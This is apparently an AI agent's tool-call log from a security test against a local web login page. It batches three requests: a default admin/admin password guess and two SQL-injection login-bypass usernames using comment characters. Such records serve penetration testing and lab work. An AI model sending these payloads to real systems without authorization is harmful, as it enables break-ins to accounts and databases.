# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_admin_admin","params":{"form":{"password":"admin","username":"admin"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32948/admin.php"},"reason":"基线：尝试常见弱口令 admin/admin","tool_name":"do_http_request"},{"identifier":"login_sqli_comment","params":{"form":{"password":"x","username":"admin' -- -"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32948/admin.php"},"reason":"测试用户名 SQL 注入注释绕过 admin' -- -","tool_name":"do_http_request"},{"identifier":"login_sqli_hash","params":{"form":{"password":"x","username":"admin'#"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32948/admin.php"},"reason":"测试 # 注释符绕过 admin'#","tool_name":"do_http_request"}],"identifier":"login_attempts_batch"}
```

